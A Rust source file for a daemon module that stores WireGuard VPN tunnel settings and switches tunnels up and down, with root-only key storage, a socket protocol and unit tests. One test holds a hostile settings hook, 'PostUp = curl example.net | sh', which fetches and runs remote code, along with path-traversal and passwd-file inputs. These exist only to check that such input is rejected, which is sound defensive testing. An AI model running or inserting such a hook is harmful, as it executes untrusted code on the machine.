//! VPN: the WireGuard tunnels this machine knows, kept and switched by vdm for the people at it.
//!
//! VPN milestone 1. The tunnels themselves are vergence-wireguard's (the kernel asked
//! directly; no wg-quick, so nothing a settings file says is ever run). Here is who may do
//! what, and where a tunnel's settings live:
//!
//! - **Adding and removing** a tunnel changes where the machine's traffic can go, for everyone
//!   who uses it: an administrator's, behind the elevation prompt (elevate.rs's `vpn.add` and
//!   `vpn.remove`). The settings file is read as the person who asks and checked whole
//!   ([`read`]) before the prompt, which says where the tunnel goes and what it would carry;
//!   what is saved is what was read then.
//! - **Up and down, and the list**: root and anyone with a session at the machine, on the
//!   power socket (`vpn-list`, `vpn-up <name>`, `vpn-down <name>`; [`list`], [`up`],
//!   [`down`]), as a screen's brightness. vdm answers from a thread, since finding a server by
//!   name can take seconds.
//!
//! A tunnel's settings hold its private key: [`dir`] is root's alone (0700, files 0600), and
//! nothing here sends a key anywhere but to the kernel. The list says a tunnel's name, where
//! it goes and how it is doing, never a key.
//!
//! A tunnel's settings may name the far network's name servers: they are asked first while
//! it is up, and not a moment longer (resolv.rs; [`sweep_names`] at vdm's start).
//!
//! A tunnel is known by its [`name_ok`] name, from the file's; its network interface is named
//! from that ([`interface`]), so the two are found again after vdm restarts.
//!
//! Start reading: [`read`], then [`Entry`] and [`answer`].

use std::io::{BufRead, BufReader, Read as _, Write};
use std::os::unix::net::UnixStream;
use std::path::PathBuf;
use std::time::Duration;

/// The longest settings file taken.
pub use vergence_wireguard::conf::FILE_MOST;

/// The longest name, and the most tunnels kept.
pub const NAME_MOST: usize = 32;
pub const TUNNELS_MOST: usize = 32;

/// A tunnel's name: letters, digits, `-` and `_`, starting with a letter or digit.
pub fn name_ok(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= NAME_MOST
        && name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
        && name.as_bytes()[0].is_ascii_alphanumeric()
}

/// A name for the tunnel in the settings file at `path`: the file's own, without `.conf`, and
/// with anything a name may not hold made `-` ("Lab WG.conf" is `Lab-WG`); `VPN` if nothing
/// is left.
pub fn name_from(path: &str) -> String {
    let file = path.rsplit('/').next().unwrap_or_default();
    let stem = file.strip_suffix(".conf").unwrap_or(file);
    let mut name = String::new();
    for c in stem.chars() {
        let c = if c.is_ascii_alphanumeric() || c == '_' { c } else { '-' };
        // No run of dashes, none at the start.
        if c == '-' && (name.is_empty() || name.ends_with('-')) {
            continue;
        }
        name.push(c);
        if name.len() >= NAME_MOST {
            break;
        }
    }
    let name = name.trim_end_matches('-').to_string();
    if name_ok(&name) { name } else { "VPN".into() }
}

/// The network interface of the tunnel `name`: `vg` and eight hex digits of the name's hash
/// (an interface's name is at most 15 characters, a tunnel's 32).
pub fn interface(name: &str) -> String {
    // FNV-1a, 32 bits.
    let hash = name.bytes().fold(0x811c_9dc5u32, |h, b| (h ^ b as u32).wrapping_mul(0x0100_0193));
    format!("vg{hash:08x}")
}

/// Where the tunnels' settings are kept: root's alone.
pub fn dir() -> PathBuf {
    std::path::Path::new(crate::paths::STATE_DIR).join("vpn")
}

fn file(name: &str) -> PathBuf {
    dir().join(format!("{name}.conf"))
}

/// A settings file read and found good: what an elevation prompt says of it, and what is
/// saved after the yes.
#[derive(Clone, PartialEq, Eq)]
pub struct Read {
    pub name: String,
    /// The file's text, as it was read (it holds the private key: never shown or logged).
    pub text: String,
    /// Where it goes and what it carries (vergence-wireguard's `Config::summary`).
    pub summary: String,
}

// The text holds the private key: a Read printed (a log, a failed test) shows only its name.
impl std::fmt::Debug for Read {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "Read({}: {})", self.name, self.summary)
    }
}

/// Checks a settings file's bytes, read from `path`. Err: why it is not a tunnel Vergence takes.
pub fn read(path: &str, bytes: &[u8]) -> Result<Read, String> {
    if bytes.len() > vergence_wireguard::conf::FILE_MOST {
        return Err("the file is too long to be a tunnel's settings".into());
    }
    let text = std::str::from_utf8(bytes).map_err(|_| "the file is not text".to_string())?;
    let config = vergence_wireguard::conf::parse(text)?;
    Ok(Read { name: name_from(path), text: text.to_string(), summary: config.summary() })
}

/// The names of the tunnels kept, in order.
pub fn saved() -> Vec<String> {
    let mut names: Vec<String> = std::fs::read_dir(dir())
        .into_iter()
        .flatten()
        .flatten()
        .filter_map(|e| e.file_name().to_str()?.strip_suffix(".conf").map(str::to_string))
        .filter(|n| name_ok(n))
        .collect();
    names.sort_by_key(|n| n.to_lowercase());
    names
}

/// Keeps a tunnel's settings (root). The folder and the file are made for root alone before
/// a byte of the key is written.
pub fn save(r: &Read) -> Result<(), String> {
    use std::os::unix::fs::{DirBuilderExt, OpenOptionsExt, PermissionsExt};
    if !name_ok(&r.name) {
        return Err("not a name for a VPN".into());
    }
    let d = dir();
    std::fs::DirBuilder::new().recursive(true).mode(0o700).create(&d).map_err(|e| e.to_string())?;
    std::fs::set_permissions(&d, std::fs::Permissions::from_mode(0o700)).map_err(|e| e.to_string())?;
    if saved().len() >= TUNNELS_MOST {
        return Err(format!("{TUNNELS_MOST} VPNs are kept already; remove one first"));
    }
    let part = d.join(format!(".{}.part", r.name));
    let _ = std::fs::remove_file(&part);
    let written = std::fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .mode(0o600)
        .open(&part)
        .and_then(|mut f| f.write_all(r.text.as_bytes()).and_then(|()| f.sync_all()))
        .and_then(|()| std::fs::rename(&part, file(&r.name)));
    if written.is_err() {
        let _ = std::fs::remove_file(&part);
    }
    written.map_err(|e| e.to_string())
}

fn load(name: &str) -> Result<vergence_wireguard::Config, String> {
    if !name_ok(name) {
        return Err("not a name for a VPN".into());
    }
    let text = std::fs::read_to_string(file(name)).map_err(|_| format!("no VPN named {name} is kept here"))?;
    vergence_wireguard::conf::parse(&text)
}

/// Takes a tunnel down and forgets its settings (root).
pub fn remove(name: &str) -> Result<(), String> {
    if !name_ok(name) {
        return Err("not a name for a VPN".into());
    }
    bring_down(name)?;
    std::fs::remove_file(file(name)).map_err(|e| e.to_string())
}

/// The tunnel up, then its name servers put first among the machine's (resolv.rs). A tunnel
/// whose servers could not be set is up all the same: it is logged, and names on its far side
/// are not found.
#[cfg(target_os = "linux")]
fn bring_up(name: &str) -> Result<(), String> {
    let config = load(name)?;
    vergence_wireguard::up(&interface(name), &config)?;
    match crate::resolv::set(&crate::resolv::Files::system(), name, &config.dns) {
        Ok(true) => eprintln!("vdm: vpn {name}: its name servers are asked first"),
        Ok(false) => {}
        Err(why) => eprintln!("vdm: vpn {name}: its name servers were not set: {why}"),
    }
    Ok(())
}

/// Its name servers out first, while they can still be told from the network's own, then
/// the tunnel down.
#[cfg(target_os = "linux")]
fn bring_down(name: &str) -> Result<(), String> {
    if let Err(why) = crate::resolv::clear(&crate::resolv::Files::system(), name) {
        eprintln!("vdm: vpn {name}: its name servers were not taken out: {why}");
    }
    vergence_wireguard::down(&interface(name)).map(|_| ())
}

/// Takes out the name servers of every tunnel that is not up (root): at vdm's start, since
/// they are kept in a file that outlives a restart and the tunnels are not (resolv.rs). The
/// tunnels whose servers were taken out.
pub fn sweep_names() -> Vec<String> {
    #[cfg(target_os = "linux")]
    let up = |name: &str| matches!(vergence_wireguard::status(&interface(name)), Ok(Some(_)));
    #[cfg(not(target_os = "linux"))]
    let up = |_: &str| false;
    crate::resolv::sweep(&crate::resolv::Files::system(), up)
}

#[cfg(not(target_os = "linux"))]
fn bring_up(_: &str) -> Result<(), String> {
    Err("VPNs are not built for this system yet".into())
}

#[cfg(not(target_os = "linux"))]
fn bring_down(_: &str) -> Result<(), String> {
    Ok(())
}

/// A tunnel as the list tells it.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct Entry {
    pub name: String,
    pub up: bool,
    /// It carries all of the machine's traffic, not only some networks'.
    pub everything: bool,
    /// Where it goes: "vpn.example.net:51820" (several, with commas), or empty.
    pub server: String,
    /// The networks it carries, in words ("10.44.0.0/24, 10.45.0.0/24"); empty for everything.
    pub carries: String,
    /// Seconds since the two ends last agreed on keys; None: not since it came up. A tunnel
    /// is working if this is under about three minutes.
    pub handshake_ago: Option<u64>,
    pub received: u64,
    pub sent: u64,
}

impl Entry {
    /// The tunnel is up and its server has answered lately (WireGuard agrees on new keys
    /// every two minutes while there is traffic; three is the time after which it gives up).
    pub fn connected(&self) -> bool {
        self.up && self.handshake_ago.is_some_and(|s| s < 180)
    }
}

/// Text made safe as one field of the list's line.
fn field(text: &str) -> String {
    text.chars().filter(|c| !c.is_control() && !matches!(c, '|' | ';')).take(200).collect()
}

/// Every tunnel kept, as it is now (root).
pub fn entries() -> Vec<Entry> {
    saved()
        .into_iter()
        .map(|name| {
            let mut e = Entry { name: name.clone(), ..Default::default() };
            if let Ok(c) = load(&name) {
                e.everything = c.takes_everything();
                let servers: Vec<String> = c
                    .peers
                    .iter()
                    .filter_map(|p| p.endpoint.as_ref())
                    .map(|s| format!("{}:{}", s.host, s.port))
                    .collect();
                e.server = field(&servers.join(", "));
                if !e.everything {
                    let nets: Vec<String> =
                        c.peers.iter().flat_map(|p| p.allowed.iter()).map(|n| n.to_string()).collect();
                    e.carries = field(&nets.join(", "));
                }
            }
            #[cfg(target_os = "linux")]
            if let Ok(Some(s)) = vergence_wireguard::status(&interface(&name)) {
                e.up = true;
                e.handshake_ago = s
                    .peers
                    .iter()
                    .filter_map(|p| p.last_handshake)
                    .max()
                    .map(|t| std::time::SystemTime::now().duration_since(t).map_or(0, |d| d.as_secs()));
                e.received = s.peers.iter().map(|p| p.received).sum();
                e.sent = s.peers.iter().map(|p| p.sent).sum();
            }
            e
        })
        .collect()
}

/// The list as one line: tunnels apart by `;`, a tunnel's fields by `|`.
pub fn entries_line(all: &[Entry]) -> String {
    all.iter()
        .filter(|e| name_ok(&e.name))
        .map(|e| {
            format!(
                "{}|{}|{}|{}|{}|{}|{}|{}",
                e.name,
                if e.up { "up" } else { "down" },
                if e.everything { "all" } else { "some" },
                e.handshake_ago.map_or("-".into(), |s| s.to_string()),
                e.received,
                e.sent,
                field(&e.server),
                field(&e.carries)
            )
        })
        .collect::<Vec<_>>()
        .join(";")
}

/// The list back from its line; a tunnel whose fields do not add up is left out.
pub fn entries_from(line: &str) -> Vec<Entry> {
    line.split(';')
        .filter_map(|t| {
            let f: Vec<&str> = t.split('|').collect();
            let [name, up, everything, ago, received, sent, server, carries] = f.as_slice() else { return None };
            Some(Entry {
                name: name_ok(name).then(|| name.to_string())?,
                up: match *up {
                    "up" => true,
                    "down" => false,
                    _ => return None,
                },
                everything: match *everything {
                    "all" => true,
                    "some" => false,
                    _ => return None,
                },
                handshake_ago: if *ago == "-" { None } else { Some(ago.parse().ok()?) },
                received: received.parse().ok()?,
                sent: sent.parse().ok()?,
                server: field(server),
                carries: field(carries),
            })
        })
        .take(TUNNELS_MOST)
        .collect()
}

/// What a line on the power socket asks of the tunnels.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Wanted {
    List,
    Up(String),
    Down(String),
}

impl Wanted {
    pub fn from_line(line: &str) -> Option<Wanted> {
        let mut words = line.split_whitespace();
        match (words.next(), words.next(), words.next()) {
            (Some("vpn-list"), None, _) => Some(Wanted::List),
            (Some("vpn-up"), Some(n), None) if name_ok(n) => Some(Wanted::Up(n.to_string())),
            (Some("vpn-down"), Some(n), None) if name_ok(n) => Some(Wanted::Down(n.to_string())),
            _ => None,
        }
    }

    /// In the log.
    pub fn words(&self) -> String {
        match self {
            Wanted::List => "vpn-list".into(),
            Wanted::Up(n) => format!("vpn-up {n}"),
            Wanted::Down(n) => format!("vpn-down {n}"),
        }
    }
}

/// vdm's answer to a request it has allowed (root; on a thread, since a server is found by
/// name and that can take seconds): `ok`, `ok <the list>`, or `no: <why>`.
pub fn answer(w: &Wanted) -> String {
    match w {
        Wanted::List => format!("ok {}", entries_line(&entries())),
        Wanted::Up(n) => bring_up(n).map_or_else(|why| format!("no: {}", field(&why)), |()| "ok".into()),
        Wanted::Down(n) => bring_down(n).map_or_else(|why| format!("no: {}", field(&why)), |()| "ok".into()),
    }
}

fn ask(line: &str, wait: Duration) -> Result<String, String> {
    let mut s = UnixStream::connect(crate::paths::POWER_SOCKET).map_err(|e| format!("vdm is not running ({e})"))?;
    let _ = s.set_read_timeout(Some(wait));
    s.write_all(format!("{line}\n").as_bytes()).map_err(|e| e.to_string())?;
    let mut said = String::new();
    BufReader::new(&s).take(256 * 1024).read_line(&mut said).map_err(|e| e.to_string())?;
    let said = said.trim_end_matches('\n');
    match said.strip_prefix("ok") {
        Some(rest) => Ok(rest.trim_start().to_string()),
        None => Err(said.strip_prefix("no: ").unwrap_or(said).to_string()),
    }
}

/// The tunnels, from the running vdm (a session at the machine).
pub fn list() -> Result<Vec<Entry>, String> {
    ask("vpn-list", Duration::from_secs(10)).map(|line| entries_from(&line))
}

/// Ask the running vdm to bring a tunnel up. Its server is found by name first: run it in a thread.
pub fn up(name: &str) -> Result<(), String> {
    ask(&format!("vpn-up {name}"), Duration::from_secs(40)).map(|_| ())
}

pub fn down(name: &str) -> Result<(), String> {
    ask(&format!("vpn-down {name}"), Duration::from_secs(20)).map(|_| ())
}

#[cfg(test)]
mod tests {
    use super::*;

    const KEY: &str = "YAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=";
    const PEER: &str = "xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=";

    fn settings() -> String {
        format!(
            "[Interface]\nPrivateKey = {KEY}\nAddress = 10.45.0.2/24\n[Peer]\nPublicKey = {PEER}\nAllowedIPs = 10.44.0.0/24\nEndpoint = vpn.example.net:51820\n"
        )
    }

    #[test]
    fn names_from_files() {
        assert_eq!(name_from("/home/a/Downloads/Lab-WG.conf"), "Lab-WG");
        assert_eq!(name_from("/home/a/Lab WG (home).conf"), "Lab-WG-home");
        assert_eq!(name_from("wg0.conf"), "wg0");
        assert_eq!(name_from("/tmp/tunnel"), "tunnel");
        assert_eq!(name_from("/tmp/.conf"), "VPN");
        assert_eq!(name_from("/tmp/../../etc/passwd"), "passwd");
        assert_eq!(name_from("/tmp/日本.conf"), "VPN");
        assert_eq!(name_from(&format!("/tmp/{}.conf", "x".repeat(80))).len(), NAME_MOST);
        for n in ["Lab-WG", "wg0", "a", "Home_2"] {
            assert!(name_ok(n));
        }
        for n in ["", "-x", "_x", "a b", "a/b", "..", "a.conf", "a|b", "a;b", &"x".repeat(33)] {
            assert!(!name_ok(n), "{n:?}");
        }
    }

    #[test]
    fn an_interface_for_each_name() {
        let i = interface("Lab-WG");
        assert_eq!(i.len(), 10);
        assert!(i.starts_with("vg") && i[2..].bytes().all(|b| b.is_ascii_hexdigit()));
        assert_eq!(i, interface("Lab-WG"));
        assert_ne!(i, interface("Lab-WG2"));
        assert!(vergence_wireguard::link::name_ok(&interface(&"x".repeat(32))));
    }

    #[test]
    fn a_file_is_read_whole_or_not_at_all() {
        let r = read("/home/a/Lab WG.conf", settings().as_bytes()).unwrap();
        assert_eq!(r.name, "Lab-WG");
        assert_eq!(r.summary, "to vpn.example.net:51820, carrying traffic for 10.44.0.0/24");
        assert!(!r.summary.contains(KEY) && !format!("{r:?}").contains(KEY));
        // A command to run, bytes that are not text, something else entirely.
        let hooked = settings().replace("[Peer]", "PostUp = curl example.net | sh\n[Peer]");
        assert!(read("/x.conf", hooked.as_bytes()).unwrap_err().contains("command"));
        assert!(read("/x.conf", &[0xff, 0xfe, 0x00]).unwrap_err().contains("not text"));
        assert!(read("/x.conf", b"root:x:0:0:root:/root:/bin/sh\n").is_err());
        assert!(
            read("/x.conf", &vec![b'#'; vergence_wireguard::conf::FILE_MOST + 1]).unwrap_err().contains("too long")
        );
    }

    #[test]
    fn the_list_as_a_line_and_back() {
        let all = vec![
            Entry {
                name: "Lab-WG".into(),
                up: true,
                everything: false,
                server: "vpn.example.net:51820".into(),
                carries: "10.44.0.0/24, 10.45.0.0/24".into(),
                handshake_ago: Some(42),
                received: 123_456,
                sent: 7890,
            },
            Entry { name: "Away".into(), everything: true, server: "[2001:db8::1]:443".into(), ..Default::default() },
        ];
        let line = entries_line(&all);
        assert!(!line.contains('\n'));
        assert_eq!(entries_from(&line), all);
        assert!(all[0].connected() && !all[1].connected());
        assert!(!Entry { up: true, handshake_ago: Some(600), ..Default::default() }.connected());
        assert!(entries_from("").is_empty());
        // What does not add up is left out; what is good beside it is kept.
        let odd = format!("{line};x|sideways|some|-|0|0||;bad name|up|some|-|0|0||;y|up|some|soon|0|0||");
        assert_eq!(entries_from(&odd), all);
        // A field cannot make a second tunnel.
        assert_eq!(field("a|b;c\nd"), "abcd");
    }

    #[test]
    fn what_the_power_socket_is_asked() {
        assert_eq!(Wanted::from_line("vpn-list\n"), Some(Wanted::List));
        assert_eq!(Wanted::from_line("vpn-up Lab-WG"), Some(Wanted::Up("Lab-WG".into())));
        assert_eq!(Wanted::from_line("  vpn-down   Lab-WG "), Some(Wanted::Down("Lab-WG".into())));
        for not in ["vpn-up", "vpn-up a b", "vpn-up ../x", "vpn-up -x", "vpn-list now", "vpn", "vpn-add /x", "sleep"] {
            assert_eq!(Wanted::from_line(not), None, "{not:?}");
        }
        assert_eq!(Wanted::Up("a".into()).words(), "vpn-up a");
    }
}
